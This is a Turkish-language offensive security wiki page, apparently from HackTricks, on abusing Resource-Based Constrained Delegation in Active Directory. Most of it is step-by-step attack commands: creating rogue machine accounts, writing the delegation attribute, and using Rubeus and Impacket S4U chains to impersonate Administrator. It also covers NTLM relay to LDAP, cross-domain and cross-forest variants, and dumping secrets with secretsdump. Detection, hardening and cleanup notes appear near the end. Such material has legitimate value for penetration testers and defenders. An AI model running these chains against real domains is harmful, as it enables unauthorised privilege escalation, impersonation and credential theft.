# <span class="translation-source-anchor" id="resource-based-constrained-delegation"></span>Kaynak Tabanlı Kısıtlı Yetkilendirme

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basics-of-resource-based-constrained-delegation"></span>Kaynak Tabanlı Kısıtlı Yetkilendirmenin Temelleri

Kaynak tabanlı kısıtlı yetkilendirme (RBCD), [kısıtlı yetkilendirmeye](constrained-delegation.md) benzer, ancak güven yönü tersine çevrilmiştir. Geleneksel kısıtlı yetkilendirme, bir sorumlunun hangi hizmetlere yetki devredebileceğini kaydeder; RBCD ise **hedef kaynakta** , hangi sorumluların bu kaynağa kullanıcı kimliğine bürünerek erişebileceğini kaydeder.<sup>[[12]](#references)</sup>

Hedef nesnenin _**msDS-AllowedToActOnBehalfOfOtherIdentity**_ özniteliği, bu kaynağa diğer kimlikler adına işlem yapmasına izin verilen sorumluları tanımlayan bir güvenlik tanımlayıcısı içerir.

Bir diğer önemli fark, bir makine hesabı üzerinde yeterli **yazma izinlerine** (`GenericAll`, `GenericWrite`, `WriteDacl`, `WriteProperty` ve benzeri haklar) sahip bir sorumlunun _**msDS-AllowedToActOnBehalfOfOtherIdentity**_ özniteliğini ayarlayabilmesidir. Geleneksel kısıtlı yetkilendirmeyi yapılandırmak genellikle daha ayrıcalıklı yönetici erişimi gerektirir.<sup>[[1]](#references)</sup>

Daha kesin olarak, klasik kısıtlı yetkilendirme ayarlarını değiştirmek genellikle bir etki alanı denetleyicisindeki `SeEnableDelegationPrivilege` hakkına bağlıdır; bu hak tipik olarak son derece ayrıcalıklı yöneticilerde bulunur. RBCD, kararı hedef nesnenin güvenlik tanımlayıcısına taşır; bu nedenle ilgili bilgisayar nesnesi özelliğine yazma erişimi, söz konusu kullanıcı hakkı olmadan da yeterli olabilir.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="new-concepts"></span>Yeni Kavramlar

`userAccountControl` içindeki **`TrustedToAuthForDelegation`** bayrağı genellikle **S4U2Self** için ön koşul olarak tanımlanır, ancak bu eksik bir açıklamadır.\
SPN'ye sahip bir hizmet sorumlusu, bu bayrak olmadan da S4U2Self isteğinde bulunabilir. `TrustedToAuthForDelegation` etkin olduğunda, döndürülen hizmet bileti **iletilebilir**; etkin olmadığında ise bilet genellikle **iletilemez**.<sup>[[5]](#references)</sup>

Geleneksel kısıtlı yetkilendirme, S4U2Proxy adımında **iletilemeyen bir TGS'yi** reddeder. RBCD, hedefin güvenlik tanımlayıcısı istekte bulunan hizmete yetki veriyorsa, bu S4U2Self biletini kabul edebilir.<sup>[[1]](#references)[[2]](#references)[[16]](#references)</sup>

### <span class="translation-source-anchor" id="attack-structure"></span>Saldırı Yapısı

> Bir **bilgisayar hesabı** üzerinde **yazma yetkisine denk ayrıcalıklara** sahipseniz, bu makineye ayrıcalıklı erişim elde edebilirsiniz.

Saldırganın kurban bilgisayar nesnesi üzerinde zaten **yazma yetkisine denk ayrıcalıklara sahip** olduğunu varsayın.

1. Saldırgan, **SPN** içeren bir hesabı **ele geçirir** veya **bir hesap oluşturur** ("Hizmet A"). Kimliği doğrulanmış bir etki alanı kullanıcısı, **_MachineAccountQuota_** tarafından belirlenen varsayılan ayar uyarınca en fazla 10 bilgisayar nesnesi oluşturabilir; bilgisayar nesnesi otomatik olarak kullanılabilir SPN'ler sağlar.
2. Saldırgan, kurban bilgisayarı (Hizmet B) üzerindeki WRITE ayrıcalığını **kötüye kullanarak** , kurban bilgisayara (Hizmet B) karşı **Hizmet A'nın herhangi bir kullanıcının kimliğine bürünmesine izin verecek şekilde kaynak tabanlı kısıtlı yetkilendirmeyi** yapılandırır.
3. Saldırgan, Hizmet A'dan Hizmet B'ye, **Hizmet B'ye ayrıcalıklı erişimi olan** bir kullanıcı için **tam S4U saldırısı** (S4U2Self ve S4U2Proxy) gerçekleştirmek üzere Rubeus kullanır.
   1. S4U2Self (ele geçirilmiş veya oluşturulmuş SPN hesabından): Hizmet A'ya **Yönetici'yi temsil eden bir TGS** isteyin (iletilemez).
   2. S4U2Proxy: **iletilemeyen bu TGS'yi** kullanarak **kurban ana bilgisayara** **Yönetici'yi** temsil eden bir hizmet bileti isteyin.
   3. Hizmet A, hedef kaynağın güvenlik tanımlayıcısında yetkilendirildiğinden, iletilemeyen bilet bu RBCD akışında yine de kullanılabilir.
4. Saldırgan, kurban ServiceB'ye **erişim sağlamak** için **bilet geçişi** yapabilir ve kullanıcıyı **taklit edebilir** .<sup>[[1]](#references)</sup>

`MachineAccountQuota=0`, varsayılan bilgisayar oluşturma yolunu kapatır; ancak hedef bilgisayar nesnesi üzerindeki yazma haklarını veya mevcut bir hesabın denetimini ortadan kaldırmaz. SPN'si olmayan, denetiminizdeki sıradan bir kullanıcı bazen [SPN'siz U2U yöntemi](#spn-less-cross-domain--cross-forest-rbcd) aracılığıyla, aynı etki alanı içinde de olmak üzere, temsilci asıl olarak kullanılabilir. Bu yol için yine de geçerli bir RBCD yazma hakkı, temsilci kullanıcının kimlik bilgileri üzerinde denetim, temsil edilebilir bir kimlik, uyumlu Kerberos şifreleme davranışı ve hesabı aksatacak bir NT karması değişikliği gerekir. Bunları ayrı önkoşullar olarak değerlendirin; RBCD özniteliğinin boş olması veya kotanın sıfır olması tek başına ne başarıyı ne de güvenliği kanıtlar.

Mevcut bir RBCD tanımlayıcısında, temsilci bilgisayar doğrudan belirtilmek yerine bir **grup** da yer alabilir. SPN içeren bir bilgisayar hesabını denetliyorsanız ve bu hesabı gruba ekleyebiliyorsanız, yeni üyelik hedef bilgisayarın RBCD özniteliğini değiştirmeden temsilci yolunu sağlayabilir. Bu yolun çalıştığı sonucuna varmadan önce grubun etkin üyelik yazma ACL'sini (reddetme ACE'leri dâhil), iç içe üyeliği ve belirteç yenilemesini, tanımlayıcıdaki yetkili SID'yi, taklit edilen hesabın temsil kısıtlamalarını ve hedef hizmet SPN'sini denetleyin.

Etki alanının _**MachineAccountQuota**_ değerini denetlemek için şunu kullanabilirsiniz:

```bash
Get-DomainObject -Identity "dc=domain,dc=local" -Domain domain.local | select MachineAccountQuota
```

## <span class="translation-source-anchor" id="attack"></span>Saldırı

### <span class="translation-source-anchor" id="creating-a-computer-object"></span>Bilgisayar Nesnesi Oluşturma

**[powermad](https://github.com/Kevin-Robertson/Powermad) ile** etki alanında bir bilgisayar nesnesi oluşturabilirsiniz:<sup>[[3]](#references)[[4]](#references)</sup>

```bash
import-module powermad
New-MachineAccount -MachineAccount SERVICEA -Password $(ConvertTo-SecureString '123456' -AsPlainText -Force) -Verbose

# Check if created
Get-DomainComputer SERVICEA
```

### <span class="translation-source-anchor" id="configuring-resource-based-constrained-delegation"></span>Kaynak Tabanlı Kısıtlı Temsilciliği Yapılandırma

**Active Directory PowerShell modülünü kullanma**<sup>[[4]](#references)</sup>

```bash
Set-ADComputer $targetComputer -PrincipalsAllowedToDelegateToAccount SERVICEA$ #Assign delegation privileges
Get-ADComputer $targetComputer -Properties PrincipalsAllowedToDelegateToAccount #Check that it worked
```

**powerview kullanma**<sup>[[3]](#references)</sup>

```bash
$ComputerSid = Get-DomainComputer FAKECOMPUTER -Properties objectsid | Select -Expand objectsid
$SD = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$ComputerSid)"
$SDBytes = New-Object byte[] ($SD.BinaryLength)
$SD.GetBinaryForm($SDBytes, 0)
Get-DomainComputer $targetComputer | Set-DomainObject -Set @{'msds-allowedtoactonbehalfofotheridentity'=$SDBytes}

#Check that it worked
Get-DomainComputer $targetComputer -Properties 'msds-allowedtoactonbehalfofotheridentity'

msds-allowedtoactonbehalfofotheridentity
----------------------------------------
{1, 0, 4, 128...}
```

### <span class="translation-source-anchor" id="performing-a-complete-s4u-attack-windowsrubeus"></span>Eksiksiz bir S4U saldırısı gerçekleştirme (Windows/Rubeus)

Öncelikle, yeni Bilgisayar nesnesini `123456` parolasıyla oluşturduk; bu nedenle bu parolanın karmasına ihtiyacımız var:<sup>[[3]](#references)[[4]](#references)</sup>

```bash
.\Rubeus.exe hash /password:123456 /user:FAKECOMPUTER$ /domain:domain.local
```

Bu, o hesabın RC4 ve AES karmalarını yazdırır.\
Şimdi saldırı gerçekleştirilebilir:<sup>[[3]](#references)[[4]](#references)</sup>

```bash
rubeus.exe s4u /user:FAKECOMPUTER$ /aes256:<aes256 hash> /aes128:<aes128 hash> /rc4:<rc4 hash> /impersonateuser:administrator /msdsspn:cifs/victim.domain.local /domain:domain.local /ptt
```

Rubeus'un `/altservice` parametresini kullanarak tek seferde istemeniz yeterlidir; böylece daha fazla hizmet için bilet oluşturabilirsiniz:

```bash
rubeus.exe s4u /user:FAKECOMPUTER$ /aes256:<AES 256 hash> /impersonateuser:administrator /msdsspn:cifs/victim.domain.local /altservice:krbtgt,cifs,host,http,winrm,RPCSS,wsman,ldap /domain:domain.local /ptt
```

> [!CAUTION]
> Kullanıcılar **"Hesap hassastır ve temsil edilemez."** olarak işaretlenebilir. Bu bayrak etkinse hesap, bu temsil akışı üzerinden taklit edilemez. BloodHound analiz sırasında bu özelliği gösterir.

### <span class="translation-source-anchor" id="linux-tooling-end-to-end-rbcd-with-impacket-2024"></span>Linux araçları: Impacket ile uçtan uca RBCD (2024 ve sonrası)

Linux'tan çalışıyorsanız, resmi Impacket araçlarını kullanarak RBCD zincirinin tamamını gerçekleştirebilirsiniz:<sup>[[6]](#references)[[7]](#references)</sup>

```bash
# 1) Create attacker-controlled machine account (respects MachineAccountQuota)
impacket-addcomputer -computer-name 'FAKE01$' -computer-pass 'P@ss123' -dc-ip 192.168.56.10 'domain.local/jdoe:Summer2025!'

# 2) Grant RBCD on the target computer to FAKE01$
#    -action write appends/sets the security descriptor for msDS-AllowedToActOnBehalfOfOtherIdentity
impacket-rbcd -delegate-to 'VICTIM$' -delegate-from 'FAKE01$' -dc-ip 192.168.56.10 -action write 'domain.local/jdoe:Summer2025!'

# 3) Request an impersonation ticket (S4U2Self+S4U2Proxy) for a privileged user against the victim service
impacket-getST -spn cifs/victim.domain.local -impersonate Administrator -dc-ip 192.168.56.10 'domain.local/FAKE01$:P@ss123'

# 4) Use the ticket (ccache) against the target service
export KRB5CCNAME=$(pwd)/Administrator.ccache
# Example: dump local secrets via Kerberos (no NTLM)
impacket-secretsdump -k -no-pass Administrator@victim.domain.local
```

Notlar
- LDAP imzalama/LDAPS zorunlu kılınmışsa `impacket-rbcd -use-ldaps ...` kullanın.
- AES anahtarlarını tercih edin; birçok modern etki alanı RC4'ü kısıtlar. Impacket ve Rubeus, yalnızca AES kullanan akışları destekler.
- Impacket bazı araçlarda `sname` değerini ("AnySPN") yeniden yazabilir; ancak mümkün olduğunda doğru SPN'yi edinin (ör. CIFS/LDAP/HTTP/HOST/MSSQLSvc).

### <span class="translation-source-anchor" id="reflective-rbcd-for-an-spn-less-kerberos-only-delegator"></span>SPN'siz, yalnızca Kerberos kullanan bir yetki devredici için yansıtmalı RBCD

**`msDS-AllowedToDelegateTo` değeri olan ancak SPN'si veya `TrustedToAuthForDelegation` değeri bulunmayan** ele geçirilmiş bir kullanıcı, [yalnızca Kerberos kullanan kısıtlı yetki devri](constrained-delegation.md#protocol-transition-vs-kerberos-only-constrained-delegation) için olağan S4U2Self ile.<sup>[[1]](#references)[[18]](#references)</sup> Kullanıcı kendi AD nesnesinde RBCD yazabiliyorsa, **kendi** saldırganın kontrolündeki, SPN'si olan bir hesap önce *kullanıcıya* yetki devredebilir.<sup>[[1]](#references)[[18]](#references)</sup> Bu RBCD geçişi, kimliğine bürünülen kullanıcı için SPN'siz hesaba yönelik devredilebilir bir bilet üretir; bu bilet, ele geçirilmiş hesabın klasik yetki devri izin listesindeki bir SPN'ye yönelik ikinci bir S4U2Proxy için kanıt olur.<sup>[[18]](#references)[[19]](#references)</sup>

SPN'siz ilk geçiş için yardımcı hesabın S4U2Proxy isteğinde **U2U** kullanması gerekir: `enc-tkt-in-skey`, KDC'nin bir SPN anahtarı aramak yerine bileti yetki devreden tarafın TGT oturum anahtarıyla şifrelemesini sağlar.<sup>[[18]](#references)[[19]](#references)</sup> KDC'nin ayrıca `PA-PAC-OPTIONS` içindeki RBCD bitine ihtiyacı vardır; yetki devreden tarafın TGT'si ve S4U2Self kanıt bileti de gerekir.<sup>[[18]](#references)[[20]](#references)</sup> Yazarın Impacket `getST.py` çatalı bu istek için `-nospn` ve `-tgt` seçeneklerini ekler; `-nospn`/`-tgt` desteği ana Impacket deposundaki PR #2324'te yer alır, bu nedenle standart `getST.py` sürümünün bu adımı desteklediğini varsaymak yerine bağlantıdaki çatalı kullanın.<sup>[[18]](#references)[[20]](#references)</sup>

Bu örnekte `svc_web` hesabının ele geçirildiği, kendi RBCD özniteliğini yazabildiği ve `host/dc01.corp.local` için yetki devrine izinli olduğu varsayılır. Ayrıca SPN'si olan bir yardımcı hesabın oluşturulabildiği, RC4'e izin verildiği ve seçilen `Administrator` hesabının yetki devrine uygun olduğu varsayılır. Ele geçirilmiş hesabın NT karmasını kullanarak bir **RC4 TGT'si** isteyin. Yazarın çatalındaki **ilk** `getST.py` sürümünü çalıştırın; `describeTicket.py` çıktısını inceleyip aşağıda kullanmak üzere **RC4 TGT oturum anahtarını** alın. Son `getST.py` adımında standart Impacket kullanılabilir. NT karmasını değiştirmeden **önce** TGT isteğini yapın; bu değişiklik, parolası sıfırlanana kadar hizmet hesabının çalışmasını aksatır.<sup>[[17]](#references)[[18]](#references)[[19]](#references)[[20]](#references)</sup>

```bash
pypykatz crypto nt 'OldPass!'
getTGT.py -hashes ':<CURRENT_NT_HASH>' 'corp.local/svc_web' -dc-ip 10.0.0.10
describeTicket.py svc_web.ccache
addcomputer.py -computer-name 'HELPER$' -computer-pass 'HelperPass!' -dc-ip 10.0.0.10 'corp.local/svc_web:OldPass!'
rbcd.py -delegate-from 'HELPER$' -delegate-to svc_web -action write -dc-ip 10.0.0.10 'corp.local/svc_web:OldPass!'
changepasswd.py 'corp.local/svc_web:OldPass!@10.0.0.10' -newhashes ':<RC4_TGT_SESSION_KEY>'
python3 ./getST.py -u2u -impersonate Administrator -nospn svc_web -tgt svc_web.ccache -dc-ip 10.0.0.10 'corp.local/HELPER$:HelperPass!'
KRB5CCNAME=svc_web.ccache impacket-getST -impersonate Administrator -spn host/dc01.corp.local -additional-ticket 'Administrator@svc_web@CORP.LOCAL.ccache' -k -no-pass -dc-ip 10.0.0.10 'corp.local/svc_web'
```

[Aşağıdaki SPN'siz RBCD yolundan](#spn-less-cross-domain--cross-forest-rbcd) farklı olarak bu zincirde, SPN'siz hesap **önce RBCD hedefi, ardından klasik KCD yetki devreden tarafı** olarak kullanılır. Yine de SPN'si olan başka bir kontrollü hesap gerekir. `MachineAccountQuota=0` ise yeni bilgisayar hesabının yerine zaten kontrol edilen, SPN'si olan bir hesap kullanılabilir; kotanın sıfır olması tek başına bu yolu engellemez.<sup>[[18]](#references)[[19]](#references)</sup>

## <span class="translation-source-anchor" id="cross-domain--cross-forest-rbcd"></span>Etki alanları ve ormanlar arası RBCD

Kontrolünüzdeki **yetki devreden sorumlu** , **kaynak bilgisayardan** **farklı bir etki alanında** (hatta **farklı bir ormanda**) bulunuyorsa, kötüye kullanım yine **RBCD** kapsamındadır; ancak bilet akışı artık tek etki alanında kullanılan olağan`S4U2Self -> S4U2Proxy` akış değildir.

### <span class="translation-source-anchor" id="cross-domain-rbcd-configure-the-foreign-principal-by-sid"></span>Etki alanları arası RBCD: yabancı sorumluyu SID ile yapılandırma

`msDS-AllowedToActOnBehalfOfOtherIdentity` değerini **farklı bir etki alanından** ayarlarken, yabancı makine/kullanıcı hedef etki alanındaki LDAP'ta ada göre **çözümlenemeyebilir** . Böyle bir durumda yetki devri girdisini sAMAccountName/UPN yerine yabancı sorumlunun **SID** 'sini kullanarak yapılandırın.

Bu durum özellikle `ntlmrelayx.py` ile NTLM'yi LDAP'a aktarırken önemlidir:<sup>[[9]](#references)</sup>

```bash
sudo ntlmrelayx.py -smb2support -t ldap://192.168.90.217 \
  --no-dump --no-da --no-validate-privs \
  --delegate-access \
  --escalate-user S-1-5-21-3104832133-133926542-3798009529-1106 \
  --sid
```

Notes:
- `--sid`, `ntlmrelayx.py`'ye `--escalate-user` seçeneğini SID olarak değerlendirmesini söyler; bu, yetki devreden hesap hedef etki alanına ait olmadığında gereklidir.
- Araç `User not found in LDAP` yazdırsa bile, güvenlik tanımlayıcısı yabancı SID'yi doğrudan sakladığından yetki devri yazma işlemi yine de başarılı olabilir.

### <span class="translation-source-anchor" id="cross-domain-rbcd-cross-realm-s4u-sequence"></span>Etki alanları arası RBCD: bölgeler arası S4U sıralaması

Yabancı asıl `msDS-AllowedToActOnBehalfOfOtherIdentity` içine eklendikten sonra, çalışan etki alanları arası akış şöyledir:<sup>[[9]](#references)[[13]](#references)</sup>

1. Yetki devreden asıl için kendi etki alanından bir **TGT** alın.
2. `krbtgt/<target-domain>` için bir **yönlendirme TGT'si** isteyin.
3. Taklit edilen kullanıcı için hedef etki alanının DC'sinde bir **bölgeler arası S4U2Self yönlendirmesi** isteyin.
4. Bu kullanıcı için gerçek **S4U2Self** biletini yetki devreden etki alanında isteyin.
5. Hedef etki alanı için bir yönlendirme bileti almak üzere yetki devreden etki alanında **S4U2Proxy** işlemini gerçekleştirin.
6. `cifs/host.target`, `host/host.target` vb. için hizmet biletini almak üzere hedef etki alanının DC'sinde son **S4U2Proxy** işlemini gerçekleştirin.

Linux'taki standart araçların etki alanları arası RBCD'de sık sık başarısız olmasının nedeni budur:<sup>[[9]](#references)</sup>
- istekteki **realm** , `TGS-REQ` içinde kullanılan TGT'nin realm'inden farklı olmak zorunda olabilir
- zincirde yalnızca `S4U2Self` veya hemen ardından tek bir `S4U2Proxy` gelen `S4U2Self` değil, **birbirinden bağımsız S4U2Proxy adımları** gerekir

### <span class="translation-source-anchor" id="cross-domain-rbcd-from-linux"></span>Linux'tan etki alanları arası RBCD

Synacktiv, iki KDC'yi açıkça ele alarak Linux'tan bölgeler arası sıralamayı yeniden üreten bir Impacket `getST.py` uygulaması yayımladı:<sup>[[9]](#references)[[11]](#references)</sup>

```bash
python3 ./getST.py dev.asgard.local/rbcd_test\$:R[...]5 -k \
  -dc-ip 192.168.90.131 \
  -targetdc 192.168.90.217 \
  -targetdomain asgard.local \
  -impersonate thor_adm \
  -spn cifs/workstation.asgard.local

KRB5CCNAME=thor_adm@cifs_workstation.asgard.local@ASGARD.LOCAL.ccache \
  ./smbclient.py "asgard.local/thor_adm@workstation.asgard.local" \
  -k -no-pass -dc-ip 192.168.90.217
```

İşlem açısından yeni bağımsız değişkenler şunlardır:
- `-dc-ip`: **yetki devreden** etki alanının DC'si
- `-targetdomain`: **kaynak bilgisayarın** etki alanı
- `-targetdc`: **kaynak** etki alanının DC'si

### <span class="translation-source-anchor" id="cross-forest-rbcd-limitations"></span>Ormanlar arası RBCD sınırlamaları

Ormanlar arası RBCD'nin önemli bir sınırlaması vardır: **taklit edilen kullanıcı, yetki devreden asılla aynı ormanda bulunmalıdır**. Başka bir deyişle, denetiminizdeki makine hesabı `valhalla.local` içindeyse ve hedef kaynak `asgard.local` içindeyse, RBCD aracılığıyla bu kaynak için istediğiniz `asgard.local` kullanıcılarını genellikle taklit **edemezsiniz** .<sup>[[9]](#references)</sup>

Şu durumlarda yine de istismar edilebilir:
- **Yetki devreden ormandaki** kullanıcı, diğer ormandaki kaynak ana bilgisayarda **yerel yönetici** (veya başka bir şekilde ayrıcalıklı) ise
- bir güven ilişkisi gerekli kimlik doğrulama yoluna izin verir ve yabancı SID, hedef bilgisayarın güvenlik tanımlayıcısında kabul edilir

### <span class="translation-source-anchor" id="cross-forest-rbcd-protocol-quirks"></span>Ormanlar arası RBCD protokolünün incelikleri

Ormanlar arası RBCD, yalnızca "etki alanları arası + güven ilişkisi" değildir. Gözlemlenen akış, yaygın araçların geçmişte gözden kaçırdığı iki incelik içerir:<sup>[[9]](#references)</sup>

1. **PA-PAC-OPTIONS=branch-aware** ayarını yapan ek bir **`PA-PAC-OPTIONS=branch-aware`** isteği
2. Başka etipler istenmiş olsa bile, son hizmet bileti **RC4** kullanılarak döndürülebilir

Uygulamadaki akış şöyledir:

1. A ormanındaki temsilci asıl için bir TGT alın.
2. A ormanındaki kimliğine bürünülen kullanıcı için **S4U2Self** isteğinde bulunun.
3. B ormanı için bir başvuru TGT'si almak üzere A ormanında **S4U2Proxy** isteğinde bulunun.
4. B ormanı için başka bir başvuru TGT'si almak üzere, A ormanında ikinci bir **S4U2Proxy** isteği gönderin; ek bilet olarak S4U2Self biletini **kullanmadan** , ancak `branch-aware` özelliğini etkinleştirerek.
5. İsteğe bağlı olarak B ormanındaki temsilci asıl için normal bir hizmet bileti isteyin (son aşamadaki kötüye kullanım için bu bilet gerekli değildir).
6. 3\. ve 4. adımlardaki başvuru biletlerini kullanarak, hedef SPN'ye yönelik, A ormanındaki kimliğine bürünülen kullanıcı için son **S4U2Proxy** biletini B ormanında isteyin.

### <span class="translation-source-anchor" id="cross-forest-rbcd-from-linux"></span>Linux'tan ormanlar arası RBCD

Aynı Synacktiv Impacket dalı bu mantık için `-forest` anahtarını ekler:<sup>[[9]](#references)[[11]](#references)</sup>

```bash
python3 ./getST.py -spn 'cifs/workstation.asgard.local' \
  -impersonate 'v_thor' \
  -dc-ip VALHALLA.local \
  valhalla.local/'desktop$' \
  -targetdc ASGARD.local \
  -targetdomain asgard.local \
  -aesKey 4[...]f \
  -forest
```

### <span class="translation-source-anchor" id="recursive-multi-domain-rbcd-3-domains"></span>Özyinelemeli, çok etki alanlı RBCD (3+ etki alanı)

**Çok etki alanlı ormanlarda** hem **S4U2Self** hem de **S4U2Proxy** tek bir başvurudan sonra durmak yerine **özyinelemeli** olabilir:

- **Özyinelemeli S4U2Self**: İlk `S4U2Self` isteği **kimliğine bürünülen kullanıcının etki alanına** gönderilir; ara üst/alt etki alanı geçişleri, `krbtgt/<REALM>` için normal `TGS-REQ` başvurularıyla yapılır, ve **son `S4U2Self` isteği** **temsilci asılın kendi etki alanında** gönderilir.
- Bu, bir makine hesabına ait **yalnızca bir TGT'ye sahip olmanın** , aynı ormandaki başka bir etki alanından gelen bir **yöneticiye** bürünmek ve `cifs/host`, `host/host`, `wsman/host` vb. istemek için yeterli olabileceği anlamına gelir.
- **Özyinelemeli S4U2Proxy** de aynı şekilde güven zincirini izler: Ara geçişlerde bir sonraki `krbtgt/<REALM>` başvurusu istenirken önceki bilet TGT olarak yeniden kullanılır; yalnızca son geçişte nihai hizmet bileti döndürülür.<sup>[[10]](#references)</sup>

Aynı orman içindeki uygulamalı bir örnek:

```bash
KRB5CCNAME=MIN-FRPERSO-01\$.ccache getST.py 'minus.sub.frperso.local/MIN-FRPERSO-01$' -k -no-pass \
  -impersonate Administrator@frperso.local -self \
  -altservice cifs/min-frperso-01.minus.sub.frperso.local

KRB5CCNAME=Administrator@frperso.local@cifs_min-frperso-01.minus.sub.frperso.local@MINUS.SUB.FRPERSO.LOCAL.ccache \
  smbclient.py frperso.local/Administrator@min-frperso-01.minus.sub.frperso.local -k -no-pass
```

### <span class="translation-source-anchor" id="spn-less-cross-domain--cross-forest-rbcd"></span>SPN'siz, etki alanları/ormanlar arası RBCD

**Temsilci asıl, SPN'si olmayan bir kullanıcıysa**, son özyinelemeli `S4U2Self` isteği **`KDC_ERR_S_PRINCIPAL_UNKNOWN`** hatasıyla başarısız olur. Geçici çözüm, **yalnızca son geçişi `S4U2Self+U2U` olarak yeniden denemektir**.<sup>[[10]](#references)</sup>

Kötüye kullanım zincirinin kısa özeti:

1. KDC'yi **RC4-HMAC (etype 23)** kullanmaya yönlendirmek için **NT karması** ile kimlik doğrulayın.
2. Önce **`-self -u2u`** isteyin ve bu bileti sonraki proxy adımından ayrı tutun.
3. `describeTicket.py` ile **TGT oturum anahtarını** çıkarın.
4. Kullanıcının **NT karmasını** bu **oturum anahtarıyla** değiştirmek için `changepasswd.py -newhashes <session_key>` kullanın.
5. `S4U2Self+U2U` biletini, ayrı bir **`-proxy`** isteği sırasında **`-additional-ticket`** olarak yeniden kullanın.

```bash
getST.py sub.frperso.local/Administrator -hashes ':<nthash>' \
  -impersonate Administrator@frperso.local -self -u2u
describeTicket.py Administrator.ccache
changepasswd.py sub.frperso.local/Administrator@sub-frperso-01.sub.frperso.local \
  -hashes ':<nthash>' -newhashes <tgt_session_key>
KRB5CCNAME=Administrator.ccache getST.py sub.frperso.local/Administrator -k -no-pass \
  -impersonate Administrator@frperso.local -proxy -proxydomain frpublic.local \
  -spn cifs/frpublic-01.frpublic.local -additional-ticket '<u2u_ticket.ccache>'
```

Çalıştırmayla ilgili uyarılar:

- **İlk güvenilen sıçrama zaten başka bir ormana gidiyorsa**, yerel Windows davranışına uyması için **dal farkındalıklı** algoritmayı (`getST.py ... -forest`) tercih edin. Yabancı ormana zincirin yalnızca **daha sonraki** bir aşamasında ulaşılıyorsa, dal farkındalığı olmayan özyinelemeli akış yine de işe yarayabilir.<sup>[[9]](#references)</sup>
- Yeni **Windows Server 2022/2025** DC'lerinde, RC4'ün kullanımdan kaldırılması nedeniyle zorunlu RC4 başarısız olup **`KDC_ERR_ETYPE_NOSUPP`** hatasını verebilir; bu, klasik SPN tabanlı RBCD AES ile çalışmaya devam etse bile **SPN'siz RBCD'yi imkânsız hâle getirebilir** .<sup>[[15]](#references)</sup>
- Kullanıcının karmasını/parolasını değiştirmeden önce **`S4U2Self+U2U` işlemini çalıştırın**: `SamrChangePasswordUser` hesap için Kerberos AES anahtarlarını **yeniden hesaplamaz** ; bu nedenle parolayı önce değiştirmek sonraki bilet isteklerini bozabilir.<sup>[[14]](#references)</sup>
- Kimliğine bürünülen hesap hâlâ **yetki devrine uygun** olmalıdır: **Protected Users** ve **`NOT_DELEGATED`** / **"Hesap hassastır ve yetki devredilemez"** ayarına sahip hesaplar zinciri engeller.

## <span class="translation-source-anchor" id="detection--hardening-notes"></span>Tespit / sağlamlaştırma notları

- Etki alanları/ormanlar arası RBCD yolları genellikle **ACL kötüye kullanımı** veya **LDAP'ye aktarma** yoluyla oluşturulur. Yaygın kurulum yollarını engellemek için DC'lerde **LDAP imzalama** ve **LDAP kanal bağlama** uygulayın.
- Bilgisayar nesnelerinde `msDS-AllowedToActOnBehalfOfOtherIdentity` özelliğine kimlerin yazabildiğini denetleyin ve **yabancı güvenlik sorumluları** dâhil, depolanan SID'leri çözümleyin.
- Güven ilişkilerinin yoğun olduğu ortamlarda **Seçmeli Kimlik Doğrulama** ve **SID filtrelemeyi** ve yabancı ormanlardaki kullanıcıların kaynak sunucularda **yerel yönetici** haklarına sahip olup olmadığını gözden geçirin.

### <span class="translation-source-anchor" id="accessing"></span>Erişim sağlama

Son komut satırı, **tam S4U saldırısını gerçekleştirecek ve TGS'yi** Administrator hesabından kurban ana makineye **belleğe** enjekte edecektir.\
Bu örnekte Administrator hesabından **CIFS** hizmeti için bir TGS istendi; böylece **C$**'ye erişebileceksiniz:

```bash
ls \\victim.domain.local\C$
```

### <span class="translation-source-anchor" id="abuse-different-service-tickets"></span>Farklı hizmet biletlerini kötüye kullanma

Şunlar hakkında bilgi edinin: [**buradaki kullanılabilir hizmet biletleri**](silver-ticket.md#available-services).

## <span class="translation-source-anchor" id="enumerating-auditing-and-cleanup"></span>Listeleme, denetleme ve temizleme

### <span class="translation-source-anchor" id="enumerate-computers-with-rbcd-configured"></span>RBCD yapılandırılmış bilgisayarları listeleme

PowerShell (SID'leri çözümlemek için SD'nin kodunu çözme):

```powershell
# List all computers with msDS-AllowedToActOnBehalfOfOtherIdentity set and resolve principals
Import-Module ActiveDirectory
Get-ADComputer -Filter * -Properties msDS-AllowedToActOnBehalfOfOtherIdentity |
  Where-Object { $_."msDS-AllowedToActOnBehalfOfOtherIdentity" } |
  ForEach-Object {
    $raw = $_."msDS-AllowedToActOnBehalfOfOtherIdentity"
    $sd  = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList $raw, 0
    $sd.DiscretionaryAcl | ForEach-Object {
      $sid  = $_.SecurityIdentifier
      try { $name = $sid.Translate([System.Security.Principal.NTAccount]) } catch { $name = $sid.Value }
      [PSCustomObject]@{ Computer=$_.ObjectDN; Principal=$name; SID=$sid.Value; Rights=$_.AccessMask }
    }
  }
```

Impacket (tek komutla okuma veya temizleme):

```bash
# Read who can delegate to VICTIM
impacket-rbcd -delegate-to 'VICTIM$' -action read 'domain.local/jdoe:Summer2025!'
```

### <span class="translation-source-anchor" id="cleanup--reset-rbcd"></span>RBCD temizleme / sıfırlama

- PowerShell (özniteliği temizleme):

```powershell
Set-ADComputer $targetComputer -Clear 'msDS-AllowedToActOnBehalfOfOtherIdentity'
# Or using the friendly property
Set-ADComputer $targetComputer -PrincipalsAllowedToDelegateToAccount $null
```

- Impacket:

```bash
# Remove a specific principal from the SD
impacket-rbcd -delegate-to 'VICTIM$' -delegate-from 'FAKE01$' -action remove 'domain.local/jdoe:Summer2025!'
# Or flush the whole list
impacket-rbcd -delegate-to 'VICTIM$' -action flush 'domain.local/jdoe:Summer2025!'
```

## <span class="translation-source-anchor" id="kerberos-errors"></span>Kerberos Hataları

